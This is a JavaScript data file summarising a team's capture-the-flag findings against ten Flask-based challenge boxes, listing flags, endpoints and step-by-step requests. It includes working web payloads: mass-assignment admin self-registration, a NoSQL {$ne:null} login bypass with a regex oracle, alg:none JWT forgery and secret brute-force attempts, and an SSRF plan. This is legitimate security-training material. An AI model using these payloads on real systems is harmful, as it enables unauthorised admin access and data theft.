/* Hack the Heck — Track 3 Findings
 * Structured data derived from FINDINGS.md.
 * No secrets, no live calls. Safe to publish.
 */
window.FINDINGS = {
  engagement: {
    event: "Hack the Heck — Track 3 · Capture the Flag",
    host: "hosted by CodeWall",
    team: "Unkskilled",
    members: ["Ana", "Gareth", "Khalid", "Lina", "Rochak"],
    scope: "c01–c10.ctf.attackfactory.com",
    stack: "All boxes: Flask / Werkzeug behind a shared Caddy",
    deadline: "Fri 11 Dec, 21:30",
    pacing: "≤10 concurrent requests · 502 = overload · no blind mass-fuzzing"
  },

  // status: captured | in-progress | blocked | down
  // severity: critical | high | medium | low
  boxes: [
    {
      id: "c01",
      role: "Records API — JWT-gated",
      vulnClass: "Authentication / session",
      severity: "high",
      status: "blocked",
      flag: null,
      summary: "Token validation is strict — alg:none and ~253 themed/common HS256 secrets all rejected. No registration, no weak creds. Needs a secret or source leak to proceed.",
      endpoints: ["POST /api/v1/auth/login", "GET /api/v1/records", "GET /api/v1/records/{id}"],
      steps: [
        "POST /api/v1/auth/login → 401 Invalid credentials (POST only, needs valid creds).",
        "GET /api/v1/records & /records/1 → 401 Token required (JWT gated; flag lives in a record).",
        "No register route anywhere (auth/register, users/register) → mass-assignment N/A.",
        "alg:none forgery → rejected. Unsigned / bad-sig → Invalid token (signature is checked).",
        "Brute 253 event-themed + common HS256 secrets × 3 payload shapes → no hit. Secret is strong/random.",
        "BLOCKED: cannot mint a sample token for an offline crack; online full brute infeasible under pacing."
      ]
    },
    {
      id: "c02",
      role: "Users API — mass assignment",
      vulnClass: "Broken access control",
      severity: "critical",
      status: "captured",
      flag: "HTH{c02_6d98ca6377324752616897bbed424f72}",
      summary: "Any anonymous visitor can self-register an administrator by adding one JSON field. The registration handler binds request fields to the user record without an allow-list, so is_admin is attacker-controlled.",
      endpoints: ["POST /api/v1/users/register", "POST /api/v1/users/login", "GET /api/v1/admin/flag"],
      steps: [
        "GET /api/v1/users/me (no creds) → 401 Token required — confirms the API base path.",
        "POST /api/v1/users/register {\"username\":\"hunter\",\"password\":\"Passw0rd123\"} → response leaks server fields incl. is_admin:false.",
        "Re-register adding the field the client never sends: {\"...\",\"is_admin\":true} → server stores the client-supplied privilege.",
        "POST /api/v1/users/login → 200 {\"token\":\"<HS256 JWT>\"}.",
        "GET /api/v1/admin/flag  Authorization: Bearer <token> → 200 returns the flag.",
        "Control: no token → 401; a normal-user token → 403 Admins only. The access check is real, and it keys off is_admin."
      ]
    },
    {
      id: "c03",
      role: "Auth API",
      vulnClass: "Injection (NoSQL)",
      severity: "high",
      status: "in-progress",
      flag: null,
      summary: "NoSQL operand {$ne} reaches the query but the bcrypt password check crashes (500) before a bypass lands. Injection surface is real; not yet weaponised.",
      endpoints: ["POST /api/auth/login"],
      steps: [
        "POST /api/auth/login — only auth route exposed.",
        "NoSQL {\"$ne\":null} on both fields → 500 (bcrypt pw-check crash), not a clean bypass.",
        "Classic string SQLi payloads → clean 401 (no SQL injection).",
        "LEAD: operand injection is present — needs an operator shape that avoids the bcrypt crash."
      ]
    },
    {
      id: "c04",
      role: "E-commerce API",
      vulnClass: "Business logic / IDOR",
      severity: "medium",
      status: "blocked",
      flag: null,
      summary: "Public product list and an order-by-id IDOR target sit behind auth. username-as-object triggers a 500 type-crash (not injectable). No way yet to mint a first token.",
      endpoints: ["GET /api/products (public)", "GET /api/orders/{id}", "POST /api/checkout", "POST /api/auth/login"],
      steps: [
        "GET /api/products → 200 public list; id=5 \"Executive Briefcase\" @ 99999 (business-logic breadcrumb).",
        "GET /api/orders/{id} exists (collection is 404) → IDOR target, but 401 Token required.",
        "POST /api/checkout → 401 (token required; contract hidden behind auth).",
        "username as object → 500 is a non-exploitable type crash; all string payloads return clean 401.",
        "JWT not forgeable (alg:none + ~70 secrets fail). Tokens are NOT shared across boxes.",
        "BLOCKED: no unauth endpoint to mint a first token; needs a secret/source leak."
      ]
    },
    {
      id: "c05",
      role: "Assets API — NoSQL bypass",
      vulnClass: "Injection (NoSQL)",
      severity: "critical",
      status: "captured",
      flag: "HTH{c05_edb29931d527c356d315bb158fa501b0}",
      summary: "Login query passes the JSON body straight into a MongoDB-style query. {$ne:null} authenticates as admin without the password; the admin asset view then leaks a notes field the public view deliberately strips.",
      endpoints: ["POST /api/auth/login", "GET /api/admin/assets", "GET /api/assets (public)"],
      steps: [
        "POST /api/auth/login {\"username\":\"admin\",\"password\":{\"$ne\":null}} → 200 {\"role\":\"admin\",\"token\":\"<JWT>\"}.",
        "Boolean oracle confirmed: {\"$regex\":\"^.*\"} → 200, {\"$regex\":\"^xyz\"} → 401 (blind extraction possible).",
        "GET /api/admin/assets  Authorization: Bearer <token> → full objects including a hidden notes field.",
        "Asset #1 notes = the flag. (Public /api/assets strips notes — broken object-level field authorization.)",
        "JWT signature verified strictly — not forged; the admin claim comes from the injected login, not tampering."
      ]
    },
    {
      id: "c06",
      role: "Unknown service",
      vulnClass: "Security misconfiguration",
      severity: "low",
      status: "in-progress",
      flag: null,
      summary: "Live behind the shared Caddy but no application route surfaced yet. Recon ongoing.",
      endpoints: ["(mapping)"],
      steps: [
        "Host responds behind the shared Caddy (Flask/Werkzeug default).",
        "No app route confirmed yet — route discovery ongoing under the pacing limit."
      ]
    },
    {
      id: "c07",
      role: "Auth API",
      vulnClass: "Injection (NoSQL)",
      severity: "high",
      status: "in-progress",
      flag: null,
      summary: "Same shape as c03 — {$ne} reaches the query but the bcrypt check crashes (500). Injection surface present, not yet bypassed.",
      endpoints: ["POST /api/auth/login"],
      steps: [
        "POST /api/auth/login — only auth route exposed.",
        "NoSQL {\"$ne\":null} → 500 (bcrypt crash), not a clean bypass.",
        "LEAD: find an operator shape that authenticates without hitting the crash."
      ]
    },
    {
      id: "c08",
      role: "Proxy API — SSRF lead",
      vulnClass: "Server-side request forgery (SSRF)",
      severity: "high",
      status: "in-progress",
      flag: null,
      summary: "A token-gated /api/proxy is a strong SSRF candidate for an internal fetch to the flag — blocked only on obtaining a first token.",
      endpoints: ["POST /api/auth/login", "GET /api/proxy"],
      steps: [
        "POST /api/auth/login → 401 (needs valid creds; no register, no guest route, default creds fail).",
        "SQLi auth bypass (10 classic payloads) → all 401, no injection.",
        "GET /api/proxy → 401 Token required — SSRF candidate.",
        "NEXT: obtain a token, then test /api/proxy?url= for an internal fetch → flag."
      ]
    },
    {
      id: "c09",
      role: "Host — TLS down",
      vulnClass: "Security misconfiguration",
      severity: "low",
      status: "down",
      flag: null,
      summary: "TLS handshake fails for its own SNI across OpenSSL, Python and Chrome — no servable certificate. Reported as an infra/deploy issue (out of our control).",
      endpoints: ["(none servable)"],
      steps: [
        "TLS handshake fails (internal_error / ERR_SSL_PROTOCOL_ERROR) for the box's own SNI.",
        "Host:c09 over a valid SNI reaches only Caddy's default empty 200.",
        "Reported to organisers as an infra/deploy issue."
      ]
    },
    {
      id: "c10",
      role: "Host — TLS down",
      vulnClass: "Security misconfiguration",
      severity: "low",
      status: "down",
      flag: null,
      summary: "Same as c09 — no servable certificate; TLS handshake fails across all clients. Reported as infra/deploy.",
      endpoints: ["(none servable)"],
      steps: [
        "TLS handshake fails for the box's own SNI (no servable cert).",
        "Host:c10 over a valid SNI hits only Caddy's default empty 200.",
        "Reported to organisers as an infra/deploy issue."
      ]
    }
  ],

  // Ordered engagement timeline
  timeline: [
    { label: "Recon started", detail: "10 boxes mapped behind shared Caddy", tone: "neutral" },
    { label: "c02 captured", detail: "Mass assignment → admin JWT → flag", tone: "good" },
    { label: "c05 captured", detail: "NoSQL bypass → admin assets → flag", tone: "good" },
    { label: "Leads open", detail: "c08 SSRF · c03/c07 NoSQL · c04 IDOR", tone: "accent" },
    { label: "c09 / c10 down", detail: "TLS infra issue — reported", tone: "bad" }
  ]
};
